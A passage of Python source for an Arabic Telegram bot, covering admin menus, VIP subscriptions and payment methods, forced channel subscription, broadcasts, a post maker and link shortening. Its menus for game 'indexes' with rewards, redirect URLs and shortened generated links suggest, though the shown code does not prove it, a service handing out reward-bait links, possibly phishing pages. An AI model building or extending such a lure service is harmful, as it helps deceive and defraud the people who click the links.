        except Exception as e: print(f"ImgBB upload failed: {e}")
    return f"data:{mime};base64,{b64_str}", False


def build_admin_inline_keyboard(cfg):
    toggle_label = "👁️ إخفاء زر صورة الإندكس" if cfg.get("show_index_logo_button", True) else "👁️ إظهار زر صورة الإندكس"
    fsub_count = len(list_force_channels())
    return InlineKeyboardMarkup(row_width=2).add(
        InlineKeyboardButton(f"📢 اشتراك إجباري ({fsub_count})", callback_data="adm_fsub_menu"),
        InlineKeyboardButton("🔱 صلاحيات VIP (آيدي/يوزر)", callback_data="adm_vip_menu"),
        InlineKeyboardButton("💳 تعديل وسائل الدفع VIP", callback_data="adm_vip_pay_menu"),
        InlineKeyboardButton("🖼️ تغيير صورة الترحيب", callback_data="adm_set_welcome_photo"),
        InlineKeyboardButton("✍️ تغيير نص الترحيب", callback_data="adm_set_welcome_text"),
        InlineKeyboardButton("🎮 تعديل الإندكسات", callback_data="adm_menu_indexes"),
        InlineKeyboardButton("🌐 تعديل المنصات", callback_data="adm_menu_platforms"),
        InlineKeyboardButton(toggle_label, callback_data="adm_toggle_logo_btn"),
        InlineKeyboardButton("🔄 استعادة الافتراضي", callback_data="adm_reset_default")
    )


def send_admin_panel(chat_id):
    cfg, _, _, _ = get_runtime_data()
    st = check_owner_online_status()
    bot.send_message(
        chat_id,
        f"⚙️ <b>لوحة التحكم</b>\n\n"
        f"• قنوات الاشتراك الإجباري: <b>{len(list_force_channels())}</b>\n"
        f"• زر تغيير صورة الإندكس: <b>{'ظاهر ✅' if cfg.get('show_index_logo_button', True) else 'مخفي 🙈'}</b>\n"
        f"• المشتركون في النسخة المدفوعة VIP: <b>{len(list_vip_members())}</b>\n"
        f"• حالة اتصال الحساب (الرد الآلي): <b>{'متصل (متوقف 🛑)' if st.get('is_online') else 'غير متصل (نشط ✅)'}</b>\n"
        f"• قاعدة البيانات: <code>{escape_html_text(SQLITE_DB_PATH)}</code>",
        parse_mode="HTML",
        reply_markup=build_admin_inline_keyboard(cfg)
    )


def check_user_access(m, is_callback=False):
    if m.chat.id == YOUR_ID or BOT_MODE == "open":
        if not ensure_force_subscribed(m, is_callback=is_callback):
            return False
        return True
    if is_callback:
        try: bot.answer_callback_query(m.id, tr(m.chat.id, "bot_not_avail_cb"))
        except Exception: pass
    else:
        lbl = tr(m.chat.id, "bot_locked_lbl") if BOT_MODE == "locked" else tr(m.chat.id, "bot_maint_lbl")
        bot.send_message(m.chat.id, tr(m.chat.id, "bot_not_avail_msg", lbl=lbl), parse_mode="HTML", reply_markup=build_locked_inline_keyboard(m.chat.id))
    return False


@bot.callback_query_handler(func=lambda call: call.data.startswith("pst_"))
def callback_post_maker(call):
    if not check_user_access(call.message, is_callback=True): return
    chat_id, data = call.message.chat.id, call.data
    if data == "pst_list":
        bot.answer_callback_query(call.id, tr(chat_id, "post_btn_saved_list"))
        send_saved_posts_list(chat_id)
    elif data.startswith("pst_ch_"):
        ch = data.replace("pst_ch_", "", 1)
        if ch not in POST_CHANNELS: return
        st = POST_BUILDER_STATE.get(chat_id) or {"step": "await_photo", "post": {"id": uuid.uuid4().hex[:8], "channel": ch, "channel_label": POST_CHANNELS[ch], "photo": "", "caption": "", "link": ""}, "is_saved": False}
        st["post"].update({"channel": ch, "channel_label": POST_CHANNELS[ch]})
        st["step"] = "await_photo"
        POST_BUILDER_STATE[chat_id] = st
        bot.answer_callback_query(call.id, POST_CHANNELS[ch])
        bot.send_message(chat_id, tr(chat_id, "post_ch_selected", ch=POST_CHANNELS[ch]), parse_mode="HTML", reply_markup=build_post_step_reply_keyboard(allow_skip=True, chat_id=chat_id))
    elif data.startswith("pst_open_"):
        pid = data.replace("pst_open_", "", 1)
        p = find_user_post(chat_id, pid)
        if not p: bot.answer_callback_query(call.id, tr(chat_id, "post_not_found")); return
        POST_BUILDER_STATE[chat_id] = {"step": "ready", "post": copy.deepcopy(p), "is_saved": True}
        bot.answer_callback_query(call.id, tr(chat_id, "post_opened_toast"))
        send_post_preview(chat_id, p, is_saved=True)
    elif data.startswith("pst_save_"):
        pid = data.replace("pst_save_", "", 1)
        st = POST_BUILDER_STATE.get(chat_id)
        p = st["post"] if (st and st.get("post", {}).get("id") == pid) else find_user_post(chat_id, pid)
        if not p: bot.answer_callback_query(call.id, tr(chat_id, "post_session_expired")); return
        existing = get_user_posts(chat_id)
        if not is_vip_user(chat_id, call.from_user.username if call.from_user else None) and not any(x.get("id") == pid for x in existing) and len(existing) >= FREE_SAVED_POSTS_LIMIT:
            bot.answer_callback_query(call.id, "🔒 VIP")
            send_vip_locked_notice(chat_id, tr(chat_id, "feat_save_more_posts", limit=FREE_SAVED_POSTS_LIMIT))
            return
        saved = save_user_post_item(chat_id, p)
        POST_BUILDER_STATE[chat_id] = {"step": "ready", "post": copy.deepcopy(saved), "is_saved": True}
        bot.answer_callback_query(call.id, tr(chat_id, "post_saved_toast"))
        send_post_preview(chat_id, saved, is_saved=True, header_note=tr(chat_id, "post_saved_note"))
    elif data.startswith("pst_del_"):
        pid = data.replace("pst_del_", "", 1)
        deleted = delete_user_post(chat_id, pid)
        if POST_BUILDER_STATE.get(chat_id, {}).get("post", {}).get("id") == pid: POST_BUILDER_STATE.pop(chat_id, None)
        bot.answer_callback_query(call.id, tr(chat_id, "post_deleted_toast") if deleted else tr(chat_id, "post_not_found"))
        bot.send_message(chat_id, tr(chat_id, "post_deleted_msg"), reply_markup=build_post_maker_reply_keyboard(chat_id))
    elif data.startswith("pst_export_"):
        pid = data.replace("pst_export_", "", 1)
        st = POST_BUILDER_STATE.get(chat_id)
        p = st["post"] if (st and st.get("post", {}).get("id") == pid) else find_user_post(chat_id, pid)
        if not p: bot.answer_callback_query(call.id, tr(chat_id, "post_not_found")); return
        bot.answer_callback_query(call.id, tr(chat_id, "post_ready_copy"))
        plain, pref = escape_html_text(format_merged_post_body(p, chat_id)), (p.get("photo") or "").strip()
        if pref:
            try: bot.send_photo(chat_id, photo=pref, caption=plain[:1020], parse_mode="HTML"); return
            except Exception: pass
        bot.send_message(chat_id, plain, parse_mode="HTML")
    elif data.startswith(("pst_edit_txt_", "pst_edit_img_", "pst_edit_lnk_")):
        if data.startswith("pst_edit_txt_"): fld, pid, prm = "edit_caption", data.replace("pst_edit_txt_", "", 1), tr(chat_id, "post_ask_new_caption")
        elif data.startswith("pst_edit_img_"): fld, pid, prm = "edit_photo", data.replace("pst_edit_img_", "", 1), tr(chat_id, "post_ask_new_photo")
        else: fld, pid, prm = "edit_link", data.replace("pst_edit_lnk_", "", 1), tr(chat_id, "post_ask_new_link")
        st = POST_BUILDER_STATE.get(chat_id)
        if st and st.get("post", {}).get("id") == pid: pobj, is_s = st["post"], st.get("is_saved", False)
        else:
            fnd = find_user_post(chat_id, pid)
            if not fnd: bot.answer_callback_query(call.id, tr(chat_id, "post_open_from_saved")); return
            pobj, is_s = copy.deepcopy(fnd), True
        POST_BUILDER_STATE[chat_id] = {"step": fld, "post": pobj, "is_saved": is_s}
        bot.answer_callback_query(call.id, tr(chat_id, "post_edit_mode"))
        bot.send_message(chat_id, prm, parse_mode="HTML", reply_markup=build_post_step_reply_keyboard(allow_skip=False, chat_id=chat_id))


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in ["لوحة التحكم", "التحكم", MAIN_ADMIN_BTN] and m.from_user and m.from_user.id == YOUR_ID)
def control_panel(m):
    for d in (PENDING_ADMIN_EDIT, POST_BUILDER_STATE): d.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    bot.send_message(m.chat.id, "⚙️ <b>لوحة التحكم</b>", parse_mode="HTML", reply_markup=build_admin_reply_keyboard(m.chat.id))
    send_admin_panel(m.chat.id)


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "📊 الإحصائيات" and m.from_user and m.from_user.id == YOUR_ID)
def show_stats(m):
    bot.send_message(m.chat.id, f"📊 <b>إحصائيات البوت:</b>\n\n👥 عدد المستخدمين المسجلين: <b>{len(get_recipient_ids())}</b>\n🔱 مشتركو النسخة المدفوعة VIP: <b>{len(list_vip_members())}</b>\n📢 قنوات الاشتراك الإجباري: <b>{len(list_force_channels())}</b>", parse_mode="HTML")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "📢 إشعار جماعي" and m.from_user and m.from_user.id == YOUR_ID)
def prompt_custom_broadcast(m):
    PENDING_ADMIN_EDIT[m.chat.id] = {"action": "custom_broadcast"}
    bot.send_message(m.chat.id, "📢 <b>إرسال إشعار جماعي</b>\n\nأرسل نص الرسالة التي تريد نشرها لجميع المستخدمين مع عداد الإرسال:", parse_mode="HTML")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔒 قفل البوت" and m.from_user and m.from_user.id == YOUR_ID)
def lock_bot(m):
    set_bot_mode("locked")
    bot.send_message(m.chat.id, "🔒 تم قفل البوت. جاري نشر إشعار الغلق الطارئ للمستخدمين...")
    start_broadcast_async(m.chat.id, "🚨 <b>تنبيه هام // إغلاق طارئ</b>\n\n🔒 تم غلق البوت مؤقتاً لأمر طارئ.\nنعتذر عن الإزعاج، وسيتم إعلامكم فور عودة الخدمة.", "🔒 <b>إشعار غلق البوت لأمر طارئ</b>", job_key="mode_change")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🚧 وضع الصيانة" and m.from_user and m.from_user.id == YOUR_ID)
def maintenance_bot(m):
    set_bot_mode("maintenance")
    bot.send_message(m.chat.id, "🚧 تم تفعيل وضع الصيانة. جاري نشر إشعار الصيانة للمستخدمين...")
    start_broadcast_async(m.chat.id, "🚧 <b>تنبيه صيانة</b>\n\nالبوت متوقف مؤقتاً لإجراء صيانة طارئة وتحسين الأداء.\nنشكركم على صبركم.", "🚧 <b>إشعار وضع الصيانة</b>", job_key="mode_change")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔓 فتح البوت" and m.from_user and m.from_user.id == YOUR_ID)
def unlock_bot(m):
    set_bot_mode("open")
    bot.send_message(m.chat.id, "🔓 تم فتح البوت. جاري نشر إشعار عودة البوت للمستخدمين...")
    start_broadcast_async(m.chat.id, "🔓 <b>تم فتح البوت من جديد</b>\n\nعادت الخدمات للعمل بشكل طبيعي، يمكنك الآن استخدام البوت مجدداً.", "🔓 <b>إشعار فتح البوت</b>", job_key="mode_change")


@bot.callback_query_handler(func=lambda call: call.data.startswith("adm_"))
def callback_admin_actions(call):
    if call.from_user.id != YOUR_ID: bot.answer_callback_query(call.id, "⛔ هذا القسم مخصص للإدارة فقط."); return
    chat_id, (cfg, platforms, indexes, _) = call.message.chat.id, get_runtime_data()
    data = call.data
    if data == "adm_back":
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, "↩️ العودة")
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="⚙️ <b>لوحة التحكم</b>\n\nاختر القسم لتعديله 👇", parse_mode="HTML", reply_markup=build_admin_inline_keyboard(cfg))
    elif data == "adm_fsub_menu":
        bot.answer_callback_query(call.id, "📢 اشتراك إجباري")
        chs = list_force_channels()
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(InlineKeyboardButton("➕ إضافة قناة اشتراك إجباري", callback_data="adm_fsub_add"))
        for idx, ch in enumerate(chs):
            kb.add(InlineKeyboardButton(f"🗑️ حذف: {ch.get('title') or ch.get('chat_ref')}", callback_data=f"adm_fsub_del_{idx}"))
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        lines = [f"• <b>{escape_html_text(c.get('title'))}</b> (<code>{escape_html_text(c.get('chat_ref'))}</code>)" for c in chs]
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text="📢 <b>إدارة قنوات الاشتراك الإجباري</b>\n\nلن تعمل الأدوات للمستخدمين حتى يشتركوا في القنوات التالية (ويجب أن يكون البوت مشرفاً فيها):\n\n" + ("\n".join(lines) if lines else "لا توجد قنوات مضافة حالياً."),
            parse_mode="HTML",
            reply_markup=kb
        )
    elif data == "adm_fsub_add":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "fsub_add"}
        bot.answer_callback_query(call.id, "➕ جاهز")
        bot.send_message(
            chat_id,
            "➕ <b>إضافة قناة اشتراك إجباري</b>\n\n"
            "أرسل يوزر القناة مثل:\n<code>@my_channel</code>\n"
            "أو معرف القناة مع رابط الدعوة:\n<code>-1001234567890 https://t.me/+InviteHash</code>",
            parse_mode="HTML"
        )
    elif data.startswith("adm_fsub_del_"):
        idx_str = data.replace("adm_fsub_del_", "", 1)
        chs = list_force_channels()
        try:
            idx = int(idx_str)
            target_ref = chs[idx]["chat_ref"]
            remove_force_channel(target_ref)
            bot.answer_callback_query(call.id, "🗑️ تم الحذف")
        except Exception:
            bot.answer_callback_query(call.id, "⚠️ تعذر الحذف")
        new_chs = list_force_channels()
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(InlineKeyboardButton("➕ إضافة قناة اشتراك إجباري", callback_data="adm_fsub_add"))
        for idx, ch in enumerate(new_chs):
            kb.add(InlineKeyboardButton(f"🗑️ حذف: {ch.get('title') or ch.get('chat_ref')}", callback_data=f"adm_fsub_del_{idx}"))
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        lines = [f"• <b>{escape_html_text(c.get('title'))}</b> (<code>{escape_html_text(c.get('chat_ref'))}</code>)" for c in new_chs]
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text="📢 <b>إدارة قنوات الاشتراك الإجباري</b>\n\n" + ("\n".join(lines) if lines else "لا توجد قنوات مضافة حالياً."),
            parse_mode="HTML",
            reply_markup=kb
        )
    elif data.startswith("adm_vdur_"):
        rest = data.replace("adm_vdur_", "", 1)
        idx_str, enc_id = rest.split("_", 1)
        try:
            preset_idx = int(idx_str)
            identifier = base64.urlsafe_b64decode(enc_id.encode("ascii")).decode("utf-8")
            _, dur_sec, dur_lbl = VIP_DURATION_PRESETS[preset_idx]
        except Exception:
            bot.answer_callback_query(call.id, "⚠️ خطأ في المدة.")
            return
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, f"✅ {dur_lbl}")
        finalize_vip_grant_message(chat_id, identifier, dur_sec, dur_lbl)
    elif data == "adm_vip_pay_menu":
        bot.answer_callback_query(call.id, "💳 تعديل وسائل الدفع")
        pm = cfg.get("vip_payment_methods") or DEFAULT_VIP_PAYMENT_METHODS
        kb = InlineKeyboardMarkup(row_width=2).add(
            InlineKeyboardButton(VIP_PAY_BTN_PAYPAL, callback_data="adm_edit_pay_paypal"),
            InlineKeyboardButton(VIP_PAY_BTN_REDOTPAY, callback_data="adm_edit_pay_redotpay"),
            InlineKeyboardButton(VIP_PAY_BTN_BARIDIMOB, callback_data="adm_edit_pay_baridimob"),
            InlineKeyboardButton(VIP_PAY_BTN_FLEXI, callback_data="adm_edit_pay_flexi")
        ).add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        lines = [f"• {v.get('label', k)}: <code>{escape_html_text(v.get('details', ''))}</code>" for k, v in pm.items()]
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="💳 <b>تعديل وسائل الدفع للنسخة VIP</b>\n\nاختر وسيلة الدفع لتعديل تفاصيلها/رسالتها التي تظهر للمستخدم عند الضغط عليها:\n\n" + "\n".join(lines), parse_mode="HTML", reply_markup=kb)
    elif data.startswith("adm_edit_pay_"):
        pk, pm = data.replace("adm_edit_pay_", "", 1), cfg.get("vip_payment_methods") or DEFAULT_VIP_PAYMENT_METHODS
        if pk in pm:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "vip_pay_details", "target": pk}
            bot.answer_callback_query(call.id, "✏️ جاهز")
            bot.send_message(chat_id, f"✏️ <b>تعديل {pm[pk].get('label', pk)}</b>\n\nالنص الحالي:\n<code>{escape_html_text(pm[pk].get('details', ''))}</code>\n\nأرسل الآن النص/البيانات الجديدة لهذه الوسيلة:", parse_mode="HTML")
    elif data == "adm_vip_menu":
        bot.answer_callback_query(call.id, "🔱 إدارة VIP")
        kb = InlineKeyboardMarkup(row_width=1).add(
            InlineKeyboardButton("➕ فتح صلاحيات VIP (بالآيدي + مدة)", callback_data="adm_vip_grant"),
            InlineKeyboardButton("➖ سحب صلاحيات VIP (بالآيدي أو اليوزر)", callback_data="adm_vip_revoke"),
            InlineKeyboardButton("📋 عرض قائمة المشتركين VIP", callback_data="adm_vip_list"),
            InlineKeyboardButton("↩️ رجوع", callback_data="adm_back")
        )
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="🔱 <b>إدارة صلاحيات النسخة المدفوعة VIP</b>\n\nيمكنك التفعيل <b>بالوقت</b> (ساعة، ساعتين، يوم، يومين، أسبوع، شهر، أو دائم) باستخدام <b>الآيدي (ID)</b> أو <b>اليوزر (@username)</b>:", parse_mode="HTML", reply_markup=kb)
    elif data in {"adm_vip_grant", "adm_vip_revoke"}:
        act = "vip_grant" if data.endswith("grant") else "vip_revoke"
        PENDING_ADMIN_EDIT[chat_id] = {"action": act}
        bot.answer_callback_query(call.id, "➕ جاهز" if act == "vip_grant" else "➖ جاهز")
        if act == "vip_grant":
            bot.send_message(
                chat_id,
                "➕ <b>تفعيل صلاحيات النسخة VIP بالآيدي والوقت</b>\n\n"
                "أرسل <b>الآيدي (أو اليوزر) + المدة</b>، أو أرسل الآيدي فقط لاختيار المدة من الأزرار:\n"
                "• <code>123456789 1h</code> (ساعة)\n"
                "• <code>123456789 2h</code> (ساعتين)\n"
                "• <code>123456789 1d</code> (يوم)\n"
                "• <code>123456789 2d</code> (يومين)\n"
                "• <code>123456789 1w</code> (أسبوع)\n"
                "• <code>123456789 1m</code> (شهر)\n"
                "• أو بالعربية: <code>123456789 ساعتين</code> / <code>123456789 يومين</code>",
                parse_mode="HTML"
            )
        else:
            bot.send_message(chat_id, "➖ <b>سحب صلاحيات النسخة المدفوعة VIP</b>\n\nأرسل <b>الآيدي (ID)</b> أو <b>اليوزر (@username)</b> للشخص:", parse_mode="HTML")
    elif data == "adm_vip_list":
        bot.answer_callback_query(call.id, "📋 القائمة")
        mbs = list_vip_members()
        bot.send_message(chat_id, f"📋 <b>قائمة المشتركين في النسخة المدفوعة VIP ({len(mbs)}):</b>\n\n" + ("\n".join(mbs) if mbs else "لا يوجد مشتركو VIP مفعّلون حالياً."), parse_mode="HTML")
    elif data == "adm_set_welcome_photo":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "welcome_photo"}
        bot.answer_callback_query(call.id, "🖼️ جاهز")
        bot.send_message(chat_id, "🖼️ أرسل الصورة أو رابطها.", parse_mode="HTML")
    elif data == "adm_set_welcome_text":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "welcome_text"}
        bot.answer_callback_query(call.id, "✍️ جاهز")
        bot.send_message(chat_id, "✍️ أرسل النص الجديد.", parse_mode="HTML")
    elif data == "adm_toggle_logo_btn":
        cfg["show_index_logo_button"] = not cfg.get("show_index_logo_button", True)
        save_bot_config(cfg)
        bot.answer_callback_query(call.id, "تم التبديل ✅")
        bot.edit_message_reply_markup(chat_id=chat_id, message_id=call.message.message_id, reply_markup=build_admin_inline_keyboard(cfg))
    elif data == "adm_reset_default":
        set_bot_mode("open")
        save_bot_config(build_default_config())
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, "🔄 تمت الاستعادة")
        bot.send_message(chat_id, "🔄 تم استعادة الإعدادات.")
    elif data == "adm_menu_indexes":
        bot.answer_callback_query(call.id, "🎮 اختر")
        kb, btns = InlineKeyboardMarkup(row_width=2), [InlineKeyboardButton(f"{info['emoji']} {info['short_name']}", callback_data=f"adm_pick_idx_{k}") for k, info in indexes.items()]
        for i in range(0, len(btns), 2): kb.row(*btns[i:i + 2])
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="🎮 <b>اختر الإندكس:</b>", parse_mode="HTML", reply_markup=kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back")))
    elif data.startswith("adm_pick_idx_"):
        ik, info = data.replace("adm_pick_idx_", ""), indexes.get(data.replace("adm_pick_idx_", ""))
        if not info: return
        bot.answer_callback_query(call.id, "تعديل")
        kb = InlineKeyboardMarkup(row_width=1).add(InlineKeyboardButton("🖼️ تغيير الصورة", callback_data=f"adm_idx_logo_{ik}"), InlineKeyboardButton("🎁 تغيير المكافأة", callback_data=f"adm_idx_reward_{ik}"), InlineKeyboardButton("🔗 رابط التوجيه", callback_data=f"adm_idx_url_{ik}"), InlineKeyboardButton("↩️ رجوع", callback_data="adm_menu_indexes"))
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text=f"{info['emoji']} <b>إعدادات {info['name']}</b>", parse_mode="HTML", reply_markup=kb)
    elif data.startswith(("adm_idx_logo_", "adm_idx_reward_", "adm_idx_url_")):
        for pfx, act, prm in [("adm_idx_logo_", "index_logo", "🖼️ أرسل الصورة أو رابطها."), ("adm_idx_reward_", "index_reward", "🎁 أرسل النص الجديد."), ("adm_idx_url_", "index_url", "🔗 أرسل الرابط الجديد.")]:
            if data.startswith(pfx):
                ik = data.replace(pfx, "")
                if ik in indexes:
                    PENDING_ADMIN_EDIT[chat_id] = {"action": act, "target": ik}
                    bot.answer_callback_query(call.id, "✅ جاهز")
                    bot.send_message(chat_id, prm)
                return
    elif data == "adm_menu_platforms":
        bot.answer_callback_query(call.id, "🌐 اختر")
        kb, btns = InlineKeyboardMarkup(row_width=2), [InlineKeyboardButton(f"{info['emoji']} {info['name']}", callback_data=f"adm_pick_plt_{k}") for k, info in platforms.items()]
        for i in range(0, len(btns), 2): kb.row(*btns[i:i + 2])
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="🌐 <b>اختر المنصة:</b>", parse_mode="HTML", reply_markup=kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back")))
    elif data.startswith("adm_pick_plt_"):
        pk, info = data.replace("adm_pick_plt_", ""), platforms.get(data.replace("adm_pick_plt_", ""))
        if not info: return
        bot.answer_callback_query(call.id, "تعديل")
        kb = InlineKeyboardMarkup(row_width=1).add(InlineKeyboardButton("🔗 رابط التوجيه", callback_data=f"adm_plt_url_{pk}"), InlineKeyboardButton("🖼️ الشعار", callback_data=f"adm_plt_logo_{pk}"), InlineKeyboardButton("↩️ رجوع", callback_data="adm_menu_platforms"))
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text=f"{info['emoji']} <b>إعدادات {info['name']}</b>", parse_mode="HTML", reply_markup=kb)
    elif data.startswith(("adm_plt_url_", "adm_plt_logo_")):
        for pfx, act, prm in [("adm_plt_url_", "platform_url", "🔗 أرسل الرابط."), ("adm_plt_logo_", "platform_logo", "🖼️ أرسل الشعار.")]:
            if data.startswith(pfx):
                pk = data.replace(pfx, "")
                if pk in platforms:
                    PENDING_ADMIN_EDIT[chat_id] = {"action": act, "target": pk}
                    bot.answer_callback_query(call.id, "✅ جاهز")
                    bot.send_message(chat_id, prm)
                return


@bot.message_handler(commands=["lang"])
def handle_lang_command(m):
    record_user_activity(m)
    if not check_user_access(m):
        return
    send_language_selection_prompt(m.chat.id)


@bot.message_handler(commands=["start"])
def start(m):
    for d in (PENDING_ADMIN_EDIT, POST_BUILDER_STATE): d.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m): return
    uid = m.from_user.id if m.from_user else m.chat.id
    langs = load_user_languages()
    if str(uid) not in langs:
        get_user_language(uid, from_user=m.from_user, auto_save_detected=True)
    send_language_selection_prompt(m.chat.id)


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in {VIP_TOGGLE_ALL_BTN_OPEN, VIP_TOGGLE_ALL_BTN_LOCK})
def handle_vip_toggle_all_button(m):
    uid = m.chat.id
    uname = m.from_user.username if m.from_user else None
    if not is_vip_user(uid, uname):
        send_vip_locked_notice(uid, tr(uid, "feat_vip_all_ctrl"))
        return
    now_open = toggle_vip_all_features(uid)
    status_msg = tr(uid, "vip_toggle_open") if now_open else tr(uid, "vip_toggle_lock")
    bot.send_message(uid, status_msg, parse_mode="HTML", reply_markup=build_main_reply_keyboard(uid, uname))


@bot.message_handler(commands=["online", "offline", "status_test"])
def handle_presence_commands(m):
    if not is_owner_user(m):
        return
    cmd = (m.text or "").strip().split()[0].lower()
    if cmd == "/online":
        _apply_owner_presence_action(m.chat.id, "online")
    elif cmd == "/offline":
        _apply_owner_presence_action(m.chat.id, "offline")
    elif cmd == "/status_test":
        _apply_owner_presence_action(m.chat.id, "test")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in OWNER_KEYBOARD_BUTTONS)
def handle_owner_keyboard_buttons(m):
    if not is_owner_user(m):
        return
    txt = m.text.strip()
    if txt == OWNER_ONLINE_BTN:
        _apply_owner_presence_action(m.chat.id, "online")
    elif txt == OWNER_OFFLINE_BTN:
        _apply_owner_presence_action(m.chat.id, "offline")
    elif txt == OWNER_TOGGLE_PAUSE_BTN:
        _apply_owner_presence_action(m.chat.id, "toggle_pause")
    elif txt == OWNER_STATUS_TEST_BTN:
        _apply_owner_presence_action(m.chat.id, "test")


@bot.message_handler(func=lambda m: bool(m.text) and is_subscription_word(m.text))
def handle_subscription_message(m):
    record_user_activity(m)
    send_subscription_reply(m.chat.id)


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("back_btn"))
def back_to_main_menu(m):
    for d in (PENDING_ADMIN_EDIT, POST_BUILDER_STATE): d.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m): return
    uname = m.from_user.username if m.from_user else None
    bot.send_message(m.chat.id, build_user_welcome_bar(m), parse_mode="HTML", reply_markup=build_main_reply_keyboard(m.chat.id, uname))


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("post_maker_btn"))
def open_post_maker_menu(m):
    for d in (PENDING_ADMIN_EDIT, POST_BUILDER_STATE): d.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m): return
    is_vip = has_vip_access_for_message(m)
    qline = tr(m.chat.id, "vip_limit_posts") if is_vip else tr(m.chat.id, "free_limit_posts", count=len(get_user_posts(m.chat.id)), limit=FREE_SAVED_POSTS_LIMIT)
    menu_txt = f"{tr(m.chat.id, 'post_hdr', from_user=m.from_user)}\n{qline}"
    if not is_vip:
        menu_txt = f"{tr(m.chat.id, 'free_notice', from_user=m.from_user)}\n\n{menu_txt}"
    bot.send_message(m.chat.id, menu_txt, parse_mode="HTML", reply_markup=build_post_maker_reply_keyboard(m.chat.id))


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("post_new_btn"))
def handle_post_new_btn(m):
    if not check_user_access(m): return
    if not has_vip_access_for_message(m) and len(get_user_posts(m.chat.id)) >= FREE_SAVED_POSTS_LIMIT:
        send_vip_locked_notice(m.chat.id, tr(m.chat.id, "feat_save_extra_posts", limit=FREE_SAVED_POSTS_LIMIT))
        return
    start_new_post_flow(m.chat.id)


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("post_saved_btn"))
def handle_post_saved_btn(m):
    if check_user_access(m): send_saved_posts_list(m.chat.id)


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("post_cancel_btn"))
def handle_post_cancel_btn(m):
    POST_BUILDER_STATE.pop(m.chat.id, None)
    if check_user_access(m): bot.send_message(m.chat.id, tr(m.chat.id, "post_cancelled"), reply_markup=build_post_maker_reply_keyboard(m.chat.id))


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("platforms_btn"))
def show_platforms_submenu(m):
    POST_BUILDER_STATE.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m): return
    _, platforms, _, _ = get_runtime_data()
    is_vip = has_vip_access_for_message(m)
    menu_txt = tr(m.chat.id, "platforms_hdr", from_user=m.from_user)
    if not is_vip:
        menu_txt = f"{tr(m.chat.id, 'free_notice', from_user=m.from_user)}\n\n{menu_txt}"
    bot.send_message(m.chat.id, menu_txt, parse_mode="HTML", reply_markup=build_platforms_reply_keyboard(platforms, is_vip=is_vip, chat_id=m.chat.id))


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("shorten_btn"))
def handle_shorten_menu_button(m):
    if not check_user_access(m): return
    is_vip = has_vip_access_for_message(m)
    remaining = None
    if not is_vip:
        ok, remaining = consume_free_shorten_quota(m.chat.id)
        if not ok:
            send_vip_locked_notice(m.chat.id, tr(m.chat.id, "feat_unlimited_short", limit=FREE_DAILY_SHORTEN_LIMIT))
            return
    last_entry = LAST_GENERATED_LINK.get(m.chat.id)
    if last_entry and last_entry.get("link"):
        wmsg = bot.send_message(m.chat.id, tr(m.chat.id, "short_loading"), parse_mode="HTML")
        slink = shorten_url(last_entry["link"])
        if not slink:
            bot.edit_message_text(chat_id=m.chat.id, message_id=wmsg.message_id, text=tr(m.chat.id, "short_failed_use_direct", link=last_entry["link"]), parse_mode="HTML")
            return
        qnote = "" if is_vip else tr(m.chat.id, "short_rem_today", rem=remaining, limit=FREE_DAILY_SHORTEN_LIMIT)
        bot.edit_message_text(
            chat_id=m.chat.id,
            message_id=wmsg.message_id,
            text=f"💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗦𝗛𝗢𝗥𝗧 ]</b>\n\n{last_entry['emoji']} {tr(m.chat.id, 'link_target_lbl')}: <b>{last_entry['name']}</b>\n\n🔗 <code>{slink}</code>{qnote}",
            parse_mode="HTML",
